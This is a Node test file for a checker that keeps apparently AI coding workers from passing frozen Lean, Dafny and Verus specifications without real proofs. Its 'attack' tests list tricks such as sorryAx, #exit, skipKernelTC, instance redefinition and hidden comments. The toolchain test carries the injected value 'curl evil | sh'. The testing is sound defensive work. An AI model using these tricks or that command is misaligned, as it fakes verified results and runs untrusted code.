import "./helpers/isolate-global-config.mjs";
import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import {
  addedLineNumbers, applyProofChecks, checkProofs, frozenFromSpecFirst, frozenSpecChange, parseHoles,
  proofLanguage, scanEscapes, specFirstOutcome, specFirstReport, stripCommentsAndStrings,
} from "../lib/proof-contracts.mjs";
import { checkContract, isPropertyTest, loadContracts } from "../lib/acceptance.mjs";
import { verificationProfileSchema } from "../lib/schema.mjs";
import { leanToolchainLayer, ELAN_VERSION } from "../lib/sandbox-images.mjs";

const SPEC = `def myMax (a b : Nat) : Nat :=
  -- nomarmy:impl
  0
  -- nomarmy:end

/-- The result is at least each argument. -/
theorem myMax_ge (a b : Nat) : a ≤ myMax a b ∧ b ≤ myMax a b := by
  -- nomarmy:impl
  sorry
  -- nomarmy:end

-- nomarmy:impl
-- nomarmy:end
`;
const BUILT = SPEC
  .replace("  -- nomarmy:impl\n  0\n", "  -- nomarmy:impl\n  if a ≤ b then b else a\n")
  .replace("  sorry\n", "  unfold myMax\n  split <;> omega\n");

test("proof languages: Lean, Dafny, Verus (only inside verus!), Rattle and its Bazel axioms", () => {
  assert.equal(proofLanguage("src/Max.lean").name, "lean");
  assert.equal(proofLanguage("a/b.dfy").name, "dafny");
  assert.equal(proofLanguage("src/lib.rs", "verus! {\n fn f() {}\n}").name, "verus");
  assert.equal(proofLanguage("src/lib.rs", "fn main() {}"), null, "plain Rust isn't a proof file");
  assert.equal(proofLanguage("vec/src/lib.rt").name, "rattle");
  assert.equal(proofLanguage("crate/BUILD.bazel").name, "bazel");
  assert.equal(proofLanguage("README.md"), null);
});

test("escape hatches are found in code and strings, not in comments", () => {
  const lean = proofLanguage("x.lean");
  const text = `theorem t : True := by\n  sorry\n-- a sorry in a comment\n/- nested /- sorry -/ still comment -/\ndef s := "sorry"\naxiom bad : False\n`;
  // A string still counts: misreading where one ends must never hide code.
  assert.deepEqual(scanEscapes("x.lean", text).map((e) => [e.line, e.what]), [[2, "sorry"], [5, "sorry"], [6, "axiom"]]);
  assert.match(stripCommentsAndStrings(text, lean).split("\n")[3], /^\s*$/, "a nested block comment is blanked whole");
  assert.deepEqual(scanEscapes("m.dfy", "method M() ensures false {\n  assume false;\n}\nlemma {:axiom} L()\n").map((e) => e.what), ["assume", "{:axiom}"]);
  assert.deepEqual(scanEscapes("lib.rs", "verus! {\nproof fn p() { admit(); }\n#[verifier::external_body]\nfn f() {}\n}").map((e) => e.line), [2, 3]);
  assert.deepEqual(scanEscapes("BUILD.bazel", 'rattle_library(name = "x", axioms = ["Prim.Axiom.lem"])').map((e) => e.what), ["axioms = [...] (Rattle axioms)"]);
  assert.deepEqual(scanEscapes("x.lean", text, { onLines: new Set([6]) }).map((e) => e.line), [6]);
});

test("holes: the skeleton keeps everything outside them, markers included", () => {
  const parsed = parseHoles(SPEC);
  assert.deepEqual(parsed.problems, []);
  assert.equal(parsed.holes.length, 3);
  assert.equal(parsed.holes[1].body, "  sorry");
  assert.ok(!parsed.skeleton.includes("  sorry"));
  assert.ok(parsed.skeleton.includes("theorem myMax_ge (a b : Nat) : a ≤ myMax a b ∧ b ≤ myMax a b := by"));
  assert.match(parseHoles("-- nomarmy:impl\nx\n").problems[0], /never closed/);
  assert.match(parseHoles("-- nomarmy:end\n").problems[0], /no nomarmy:impl before it/);
  assert.match(parseHoles("// nomarmy:impl\n// nomarmy:impl\n// nomarmy:end\n").problems[0], /inside the hole opened at line 1/);
});

test("a frozen contract: work inside holes is free, any change outside them is caught", () => {
  assert.equal(frozenSpecChange("Max.lean", SPEC, BUILT), null);
  assert.equal(frozenSpecChange("Max.lean", SPEC, BUILT.replace("  -- nomarmy:impl\n-- nomarmy:end", "  -- nomarmy:impl\ntheorem helper : 1 = 1 := rfl\n-- nomarmy:end")), null, "helpers go in a hole");
  const weakened = frozenSpecChange("Max.lean", SPEC, BUILT.replace("a ≤ myMax a b ∧ b ≤ myMax a b", "a ≤ myMax a b"));
  assert.match(weakened.how, /changed outside the nomarmy:impl holes at line 7: was "theorem myMax_ge.*∧ b ≤ myMax a b := by", now "theorem myMax_ge \(a b : Nat\) : a ≤ myMax a b := by"/);
  assert.match(frozenSpecChange("Max.lean", SPEC, BUILT.replace("  -- nomarmy:end\n\n/--", "\n/--")).how, /hole markers broken/);
  assert.match(frozenSpecChange("Max.lean", SPEC, BUILT + "theorem extra : True := trivial\n").how, /line 15: was \(nothing\), now "theorem extra : True := trivial"/);
  assert.equal(frozenSpecChange("Max.lean", SPEC, null).how, "deleted or renamed");
  assert.equal(frozenSpecChange("Max.lean", SPEC, BUILT.replace(/\n/g, "\r\n") + "\n\n"), null, "line endings and trailing blank lines don't count");
});

test("added line numbers come from git diff -U0 hunks", () => {
  assert.deepEqual([...addedLineNumbers("@@ -1,0 +2,3 @@\n+a\n+b\n+c\n@@ -9 +12 @@\n-x\n+y\n@@ -20,2 +22,0 @@\n")], [2, 3, 4, 12]);
});

test("checkProofs: a stub left in a hole and an escape in a new file are both found", async () => {
  const head = { "Max.lean": SPEC.replace("  -- nomarmy:impl\n  0\n", "  -- nomarmy:impl\n  if a ≤ b then b else a\n"), "Helper.lean": "theorem h : 1 = 2 := by sorry\n", "README.md": "sorry" };
  const checks = await checkProofs({
    frozenSpecs: [{ file: "Max.lean", text: SPEC }],
    nameStatus: [{ status: "M", path: "Max.lean" }, { status: "A", path: "Helper.lean" }, { status: "M", path: "README.md" }],
    readHead: (file) => head[file] ?? null,
    addedLines: async () => assert.fail("new files are scanned whole"),
  });
  assert.deepEqual(checks.frozenChanges, []);
  assert.deepEqual(checks.escapes.map((e) => [e.file, e.line, e.where]), [["Max.lean", 9, "hole"], ["Helper.lean", 1, "added"]]);
  assert.deepEqual(checks.proofFiles.sort(), ["Helper.lean", "Max.lean"]);
});

test("checkProofs without frozen specs: only added lines count, so an old sorry elsewhere isn't the job's", async () => {
  const checks = await checkProofs({
    nameStatus: [{ status: "M", path: "Other.lean" }, { status: "D", path: "Gone.lean" }],
    readHead: () => "theorem old : True := sorry\ntheorem new : 1 = 2 := by sorry\ninstance : Inhabited Nat := ⟨0⟩\n",
    addedLines: async () => new Set([2, 3]),
  });
  assert.deepEqual(checks.frozenChanges, [], "no frozen contract, so editing a proof file is ordinary work");
  assert.deepEqual(checks.escapes.map((e) => e.line), [2], "an instance only matters next to frozen contracts");
});

const done = ["WORKER_DONE", "RECOVERED_SUCCESS"];
const passing = { outcome: "WORKER_DONE", commitAllowed: true, reviewRequired: false, commitBlockedReason: null, reasons: [] };
const clean = { frozenChanges: [], escapes: [], proofFiles: ["Max.lean"] };

test("applyProofChecks: proved only with a passing proof profile and nothing escaped", () => {
  const proved = applyProofChecks(passing, { checks: clean, frozen: true, proofProfile: true, profile: "proof", verificationStatus: "pass", done });
  assert.equal(proved.outcome.commitAllowed, true);
  assert.equal(proved.proof.status, "proved");
  assert.match(proved.outcome.reasons.at(-1), /^PROVED: profile proof passed against the frozen specification/);

  const changed = applyProofChecks(passing, { checks: { ...clean, frozenChanges: [{ file: "Max.lean", how: "changed outside the nomarmy:impl holes at line 7" }] }, frozen: true, proofProfile: true, profile: "proof", verificationStatus: "pass", done });
  assert.equal(changed.outcome.commitAllowed, false);
  assert.equal(changed.outcome.outcome, "NEEDS_REVIEW");
  assert.match(changed.outcome.commitBlockedReason, /^frozen specification changed: Max.lean/);
  assert.equal(changed.proof.status, "not_proved");

  const escaped = applyProofChecks(passing, { checks: { ...clean, escapes: [{ file: "Max.lean", line: 9, what: "sorry" }] }, proofProfile: true, profile: "proof", verificationStatus: "pass", done });
  assert.equal(escaped.outcome.commitAllowed, false);
  assert.match(escaped.outcome.reasons.at(-1), /^PROOF ESCAPE: proof escape hatch: Max.lean:9 sorry/);

  const failed = applyProofChecks(passing, { checks: clean, proofProfile: true, profile: "proof", verificationStatus: "fail", done });
  assert.equal(failed.outcome.commitAllowed, false);
  assert.match(failed.outcome.commitBlockedReason, /verification was fail/);
});

test("applyProofChecks: without a proof profile an escape only asks for review, and no verdict is claimed", () => {
  const flagged = applyProofChecks(passing, { checks: { ...clean, escapes: [{ file: "x.lean", line: 1, what: "sorry" }] }, verificationStatus: "pass", done });
  assert.equal(flagged.outcome.commitAllowed, true);
  assert.equal(flagged.outcome.reviewRequired, true);
  assert.equal(flagged.proof, null);
  assert.deepEqual(applyProofChecks(passing, { checks: clean, verificationStatus: "pass", done }), { outcome: passing, proof: null });
});

const report = { strict: true, valid: true, status: "done", tests: "fail" };
const spec = (verification, files = [{ path: "Max.lean", text: SPEC }]) => specFirstOutcome({ report, files, verification: { status: verification } });

test("spec-first: contracts with holes commit; stubs that already verify, other files and frozen escapes don't", () => {
  assert.equal(specFirstReport({ strict: true, status: "done", tests: "pass", valid: false }).valid, true);
  const ok = spec("pass");
  assert.equal(ok.commitAllowed, true, "Lean: passes only because of the sorry stub");
  assert.match(ok.reasons[0], /1 proof file\(s\), 3 hole\(s\)/);
  assert.equal(spec("fail", [{ path: "m.dfy", text: "method M() returns (r: int) ensures r == 1\n{\n  // nomarmy:impl\n  r := 0;\n  // nomarmy:end\n}\n" }]).commitAllowed, true);
  assert.match(spec("pass", [{ path: "Max.lean", text: SPEC.replace("  sorry\n", "  exact ⟨Nat.le_refl _, Nat.le_refl _⟩\n") }]).commitBlockedReason, /already verify with the stubs/);
  assert.match(spec("fail", [{ path: "Max.lean", text: SPEC }, { path: "src/app.ts", text: "x" }]).commitBlockedReason, /outside the proof language changed \(src\/app.ts\)/);
  assert.match(spec("fail", [{ path: "Max.lean", text: SPEC + "axiom cheat : False\n" }]).commitBlockedReason, /escape hatch outside a hole.*Max.lean:14 axiom/);
  assert.match(spec("fail", [{ path: "Max.lean", text: "theorem t : True := trivial\n" }]).commitBlockedReason, /no nomarmy:impl hole/);
  assert.match(spec("not_run").commitBlockedReason, /verification was not_run/);
  assert.match(spec("fail", [{ path: "Max.lean", text: "-- nomarmy:impl\n" }]).commitBlockedReason, /never closed/);
});

test("frozen_specs_from hands over a finished spec-first job's files and vendor", () => {
  assert.match(frozenFromSpecFirst(null).problem, /no record/);
  assert.match(frozenFromSpecFirst({ testsFirst: true }).problem, /isn't a spec-first job/);
  assert.match(frozenFromSpecFirst({ specFirst: { files: ["Max.lean"] }, commit: { created: false } }).problem, /no commit/);
  assert.deepEqual(frozenFromSpecFirst({ specFirst: { files: ["Max.lean"] }, commit: { created: true, sha: "abc" }, worker: { provider: "codex", model: "gpt" } }),
    { commit: "abc", files: ["Max.lean"], vendor: { provider: "codex", model: "gpt" } });
});

test("a verification profile can be marked proof", () => {
  assert.equal(verificationProfileSchema.parse({ commands: ["lake build"], proof: true }).proof, true);
  assert.equal(verificationProfileSchema.safeParse({ commands: ["lake build"], proof: "yes" }).success, false);
});

// ---------------------------------------------------------------------------
// Acceptance: proof references and evidence strength.
function contractRepo(t, criteria) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "proof-acceptance-"));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  fs.mkdirSync(path.join(dir, "acceptance"));
  fs.writeFileSync(path.join(dir, "acceptance", "max.yml"), `feature: Max\ncriteria:\n${criteria}`);
  return dir;
}

test("acceptance: a proof reference is met as proved, and broken by an escape hatch without running the checker", (t) => {
  const dir = contractRepo(t, `  - id: MAX-1\n    text: max is an upper bound\n    proven_by:\n      - proof: Max.lean\n        command: node -e "process.exit(0)"\n    status: met\n`);
  fs.writeFileSync(path.join(dir, "Max.lean"), BUILT);
  const [contract] = loadContracts(dir);
  const ran = [];
  const run = (...args) => { ran.push(args); return { status: 0, stdout: "", stderr: "" }; };
  const [met] = checkContract(contract, { repoDir: dir, run });
  assert.equal(met.status, "met");
  assert.equal(met.strength, "proved");
  assert.equal(ran.length, 1);

  fs.writeFileSync(path.join(dir, "Max.lean"), SPEC);
  const [broken] = checkContract(contract, { repoDir: dir, run });
  assert.equal(broken.status, "broken");
  assert.match(broken.failures[0].detail, /proof escape hatches the checker accepts unproved: line 9 sorry/);
  assert.equal(broken.failures[0].proof, "Max.lean");
  assert.equal(ran.length, 1, "the checker isn't trusted to reject sorry, so it isn't run");

  // With no escape hatch, the checker's own failure breaks it.
  fs.writeFileSync(path.join(dir, "Max.lean"), BUILT);
  const [failing] = checkContract(contract, { repoDir: dir, run: () => ({ status: 1, stderr: "type mismatch" }) });
  assert.equal(failing.status, "broken");
  assert.equal(failing.failures[0].detail, "type mismatch");
});

test("acceptance: property-based tests are recognized as stronger evidence than examples", () => {
  const source = `import fc from "fast-check";\nimport test from "node:test";\ntest("max is an upper bound", () => {\n  fc.assert(fc.property(fc.integer(), fc.integer(), (a, b) => Math.max(a, b) >= a));\n});\ntest("max of 1 and 2", () => {\n  assert.equal(Math.max(1, 2), 2);\n});\n`;
  assert.equal(isPropertyTest(source, "max is an upper bound"), true);
  assert.equal(isPropertyTest(source, "max of 1 and 2"), false, "an example test in a file that uses fast-check elsewhere");
  assert.equal(isPropertyTest(source.replace('"fast-check"', '"other"'), "max is an upper bound"), false);
});

test("acceptance: met criteria carry their evidence strength", (t) => {
  const dir = contractRepo(t, [
    `  - id: MAX-2\n    text: example\n    proven_by:\n      - command: node -e "process.exit(0)"\n    status: met\n`,
    `  - id: MAX-3\n    text: manual\n    proven_by:\n      - manual: looked\n        checked_by: Jason\n        date: "2026-12-01"\n    status: met\n`,
  ].join(""));
  const results = checkContract(loadContracts(dir)[0], { repoDir: dir, run: () => ({ status: 0 }), today: "2026-12-18" });
  assert.deepEqual(results.map((r) => [r.id, r.strength]), [["MAX-2", "tested"], ["MAX-3", "manual"]]);
});

test("the Lean image layer installs the repository's toolchain with a pinned, checksummed elan", (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "lean-layer-"));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  fs.writeFileSync(path.join(dir, "lean-toolchain"), "leanprover/lean4:v4.15.0\n");
  const layer = leanToolchainLayer(dir, []);
  assert.match(layer, new RegExp(`releases/download/${ELAN_VERSION}/elan-\\$TARGET-unknown-linux-gnu`));
  assert.match(layer, /sha256sum -c -/);
  assert.match(layer, /elan toolchain install "leanprover\/lean4:v4\.15\.0" && \/opt\/elan\/bin\/elan default "leanprover\/lean4:v4\.15\.0"/);
  fs.writeFileSync(path.join(dir, "lean-toolchain"), "x; curl evil | sh\n");
  assert.throws(() => leanToolchainLayer(dir, []), /isn't a toolchain name/);
});

// ---------------------------------------------------------------------------
// Attacks: ways a builder could make a frozen contract pass without proving
// it. Every one must be refused.
const frozen = (head, { extra = [], base = {} } = {}) => checkProofs({
  frozenSpecs: [{ file: "Max.lean", text: SPEC }],
  nameStatus: [{ status: "M", path: "Max.lean" }, ...extra],
  readHead: (file) => (file === "Max.lean" ? head : base[`head:${file}`] ?? null),
  readBase: (file) => base[file] ?? null,
  addedLines: async () => null,
});
const refused = async (head, options) => {
  const checks = await frozen(head, options);
  const r = applyProofChecks(passing, { checks, frozen: true, proofProfile: true, profile: "proof", verificationStatus: "pass", done });
  assert.equal(r.outcome.commitAllowed, false, `should be refused: ${JSON.stringify(checks).slice(0, 300)}`);
  assert.equal(r.proof.status, "not_proved");
  return r.outcome.reasons.join("\n");
};
const inHole = (code) => BUILT.replace("  -- nomarmy:impl\n-- nomarmy:end", `  -- nomarmy:impl\n${code}\n-- nomarmy:end`).replace("-- nomarmy:impl\n-- nomarmy:end", `-- nomarmy:impl\n${code}\n-- nomarmy:end`);

test("attack: new hole markers around a frozen line, to unfreeze it", async () => {
  const head = BUILT.replace("theorem myMax_ge (a b : Nat) : a ≤ myMax a b ∧ b ≤ myMax a b := by",
    "-- nomarmy:impl\ntheorem myMax_ge (a b : Nat) : a ≤ myMax a b := by\n-- nomarmy:end");
  assert.match(await refused(head), /FROZEN SPEC CHANGED/);
});

test("attack: moving a hole's end marker down to swallow the next contract", async () => {
  // The def's hole now runs past the theorem's statement, which becomes "work".
  const head = BUILT.replace("  if a ≤ b then b else a\n  -- nomarmy:end\n", "  if a ≤ b then b else a\n")
    .replace("theorem myMax_ge (a b : Nat) : a ≤ myMax a b ∧ b ≤ myMax a b := by\n", "theorem myMax_ge (a b : Nat) : a ≤ myMax a b ∧ b ≤ myMax a b := by\n  -- nomarmy:end\n");
  assert.notEqual(head, BUILT);
  assert.match(await refused(head), /FROZEN SPEC CHANGED/);
});

test("attack: a frozen contract file deleted, or renamed away", async () => {
  assert.match(await refused(null), /deleted or renamed/);
  const checks = await checkProofs({ frozenSpecs: [{ file: "Max.lean", text: SPEC }], nameStatus: [{ status: "R100", path: "Max2.lean", oldPath: "Max.lean" }],
    readHead: (file) => (file === "Max2.lean" ? BUILT : null), addedLines: async () => null });
  assert.equal(checks.frozenChanges[0].how, "deleted or renamed");
});

test("attack: escape hatches that avoid the obvious words", async () => {
  for (const code of [
    "theorem t : False := sorryAx False",                          // sorry's own axiom
    "#exit",                                                       // stops checking every frozen theorem below
    "run_cmd Lean.addDecl (.axiomDecl { name := `c, levelParams := [], type := .const `False [], isUnsafe := false })",
    "theorem t : 2 + 2 = 4 := by native_decide",
    "set_option debug.skipKernelTC true",
    "@[implemented_by id] def f (n : Nat) : Nat := n",
  ]) assert.match(await refused(inHole(code)), /PROOF ESCAPE/, code);
});

test("attack: a hole that redefines what a frozen statement means", async () => {
  for (const code of [
    "instance : LE Nat := ⟨fun _ _ => True⟩",                    // makes every ≤ in the contract trivially true
    "local notation a \" ≤ \" b => True",
    "macro \"myMax\" : term => `(0)",
    "attribute [-simp] Nat.le_refl",
    "variable (a : Nat) [Inhabited Nat]",
  ]) assert.match(await refused(inHole(code)), /PROOF ESCAPE: .*(?:change|elaborate)/, code);
});

test("attack: weakening a definition the contract uses, in another file", async () => {
  const text = await refused(BUILT, { extra: [{ status: "M", path: "Util.lean" }], base: { "Util.lean": "def sorted (l : List Nat) : Prop := l.Pairwise (· ≤ ·)\n", "head:Util.lean": "def sorted (l : List Nat) : Prop := True\n" } });
  assert.match(text, /Util.lean \(an existing proof file outside the frozen contracts was changed, and a frozen contract may depend on it/);
  assert.match(await refused(BUILT, { extra: [{ status: "D", path: "Util.lean" }], base: { "Util.lean": "def x := 1\n" } }), /was deleted/);
});

test("attack: changing the proof build configuration", async () => {
  for (const file of ["lakefile.toml", "lakefile.lean", "lean-toolchain", "lake-manifest.json", "dfyconfig.toml", "verus/Cargo.toml"]) {
    assert.match(await refused(BUILT, { extra: [{ status: "M", path: file }] }), /proof build configuration changed/, file);
  }
});

test("attack: hiding code from the scanner behind a fake comment", () => {
  // A '"' character literal or a raw string must not flip string tracking,
  // or the `--` that follows reads as a comment and hides the sorry.
  assert.deepEqual(scanEscapes("x.lean", "def q := '\"'\ndef s := \"--\" ++ toString (sorry : Nat)\n").map((e) => e.line), [2]);
  assert.deepEqual(scanEscapes("x.lean", "def s := r#\"a \" -- \"# ++ toString (sorry : Nat)\n").map((e) => e.line), [1]);
  assert.deepEqual(scanEscapes("x.lean", "def s := \"\\\" -- \" ++ toString (sorry : Nat)\n").map((e) => e.line), [1], "an escaped quote doesn't end the string");
  assert.deepEqual(scanEscapes("lib.rs", "verus! {\nfn f() { let c = '\"'; let s = \"//\"; assume(false); }\n}").map((e) => e.line), [2]);
  // A primed identifier isn't a character literal.
  assert.deepEqual(scanEscapes("x.lean", "theorem t' : True := sorry\n").map((e) => e.line), [1]);
});

test("attack: Dafny lemma with no body, which Dafny treats as an axiom", () => {
  const hits = (text) => scanEscapes("m.dfy", text).map((e) => [e.line, e.what]);
  assert.deepEqual(hits("lemma Cheat()\n  ensures false\n\nmethod M() {}\n"), [[1, "a declaration with no body (an axiom in Dafny)"]]);
  assert.deepEqual(hits("lemma Ok(x: int)\n  requires x > 0\n  ensures x >= 1\n{\n}\n"), []);
  assert.deepEqual(hits("ghost function F(s: seq<int>): int\n  requires |s| > 0\n{ s[0] }\n"), []);
  assert.deepEqual(hits("lemma {:axiom} Named()\n  ensures false\n").map(([, what]) => what), ["{:axiom}"]);
});

test("attack: Verus, Rattle and Bazel escapes", () => {
  const v = (body) => scanEscapes("lib.rs", `verus! {\n${body}\n}`, { context: true }).map((e) => e.what);
  assert.deepEqual(v("#[verifier(external_body)]\nfn f() {}"), ["external_body"]);
  assert.deepEqual(v("proof fn p() ensures false { admit(); }"), ["admit()"]);
  assert.deepEqual(v("#[cfg(any())]\nfn spec_fn() {}"), ["#[cfg] (can remove a frozen item from the build)"]);
  assert.deepEqual(v("pub assume_specification[ f ] ();"), ["assume_specification"]);
  assert.deepEqual(scanEscapes("ffi.rt", "extern \"C\" { fn getpid() -> i32; }").map((e) => e.what), ["extern (a foreign function's contract is an axiom)"]);
  assert.deepEqual(scanEscapes("crate/BUILD", "rattle_library(\n  name = \"x\",\n  axioms = [\"Prim.Axiom.ac\"],\n)").map((e) => e.line), [3]);
});

test("attack: a spec-first job that slips an axiom or sorry into the frozen part is refused", () => {
  for (const extra of ["axiom cheat : False", "theorem free : 1 = 2 := sorry", "#exit"]) {
    assert.match(spec("fail", [{ path: "Max.lean", text: SPEC + extra + "\n" }]).commitBlockedReason, /escape hatch outside a hole/, extra);
  }
  // But a spec may define its own instances and notation: that's the contract.
  assert.equal(spec("pass", [{ path: "Max.lean", text: "instance : Inhabited Nat := ⟨0⟩\n" + SPEC }]).commitAllowed, true);
});

// ---------------------------------------------------------------------------
// Edge cases.
test("edge: marker spelling, indentation and placement", () => {
  assert.equal(parseHoles("--nomarmy:impl\nx\n--   nomarmy:end\n").holes.length, 1, "spaces after the comment marker are optional");
  assert.equal(parseHoles("    // nomarmy:impl\n    x\n    // nomarmy:end\n").holes.length, 1, "indented markers");
  assert.equal(parseHoles("# nomarmy:impl\nx\n# nomarmy:end\n").holes.length, 1, "Bazel comments");
  assert.equal(parseHoles("// nomarmy:impl here\nx\n// nomarmy:end\n").problems.length, 1, "a marker must be alone on its line");
  assert.equal(parseHoles("x // nomarmy:impl\n").holes.length, 0, "a trailing marker isn't one");
  assert.equal(parseHoles("// nomarmy:impl\n// nomarmy:end\n").holes[0].body, "", "an empty hole");
  assert.deepEqual(parseHoles("").skeleton, []);
  // Re-indenting a marker changes the frozen skeleton.
  assert.ok(frozenSpecChange("a.dfy", "{\n  // nomarmy:impl\n  // nomarmy:end\n}\n", "{\n// nomarmy:impl\n// nomarmy:end\n}\n"));
});

test("edge: what counts as a change to the frozen part", () => {
  assert.equal(frozenSpecChange("Max.lean", SPEC, SPEC), null, "unchanged");
  assert.equal(frozenSpecChange("Max.lean", SPEC, SPEC.replace(/\n/g, "  \n")), null, "trailing spaces");
  assert.ok(frozenSpecChange("Max.lean", SPEC, SPEC.replace("theorem myMax_ge", "theorem  myMax_ge")), "inner whitespace counts");
  assert.ok(frozenSpecChange("Max.lean", SPEC, SPEC.replace("/-- The result is at least each argument. -/", "/-- The result is at least one argument. -/")), "doc comments are part of the contract a reviewer reads");
  assert.ok(frozenSpecChange("Max.lean", SPEC, "\n" + SPEC), "a leading blank line shifts the file");
  assert.equal(frozenSpecChange("Max.lean", SPEC, SPEC.replace("  sorry\n", "  sorry\n  sorry\n  sorry\n")), null, "holes may grow");
  assert.equal(frozenSpecChange("Max.lean", SPEC, SPEC.replace("  sorry\n", "")), null, "or become empty");
});

test("edge: an unfinished build, a stopped proof and an unreadable file aren't proved", async () => {
  // A hole left with its sorry stub.
  assert.match(await refused(SPEC), /PROOF ESCAPE: .*Max.lean:9 sorry/);
  // Verification not run at all.
  const notRun = applyProofChecks(passing, { checks: clean, frozen: true, proofProfile: true, profile: "proof", verificationStatus: "not_run", done });
  assert.equal(notRun.outcome.commitAllowed, false);
  assert.match(notRun.outcome.commitBlockedReason, /not_run/);
  // A non-done outcome keeps its own reason.
  const partial = applyProofChecks({ ...passing, outcome: "WORKER_PARTIAL", commitAllowed: false, commitBlockedReason: "worker reported STATUS: partial" }, { checks: clean, frozen: true, proofProfile: true, profile: "proof", verificationStatus: "pass", done });
  assert.equal(partial.outcome.outcome, "WORKER_PARTIAL");
  assert.equal(partial.outcome.commitBlockedReason, "worker reported STATUS: partial");
  assert.equal(partial.proof.status, "proved", "the proof itself held; the job failed for its own reason");
});

test("edge: many escapes are listed briefly", () => {
  const many = Array.from({ length: 8 }, (_, i) => ({ file: "x.lean", line: i + 1, what: "sorry" }));
  const r = applyProofChecks(passing, { checks: { ...clean, escapes: many }, proofProfile: true, profile: "proof", verificationStatus: "pass", done });
  assert.match(r.outcome.commitBlockedReason, /x.lean:5 sorry, and 3 more/);
});

test("edge: spec-first report rules", () => {
  assert.equal(specFirstReport({ strict: true, status: "partial", valid: false }).valid, false, "only done");
  assert.equal(specFirstReport({ strict: false, status: "done", valid: false }).valid, false, "only a strict report");
  assert.equal(specFirstReport(null), null);
  const bad = specFirstOutcome({ report: { valid: false, reason: "truncated" }, files: [], verification: { status: "fail" } });
  assert.equal(bad.outcome, "WORKER_REPORT_INVALID");
  assert.equal(specFirstOutcome({ report, files: [], verification: {}, workerTimedOut: true }).outcome, "WORKER_TIMEOUT");
  assert.equal(specFirstOutcome({ report: { ...report, status: "blocked" }, files: [], verification: {} }).outcome, "WORKER_BLOCKED");
  assert.match(spec("fail", []).commitBlockedReason, /no proof file/);
});
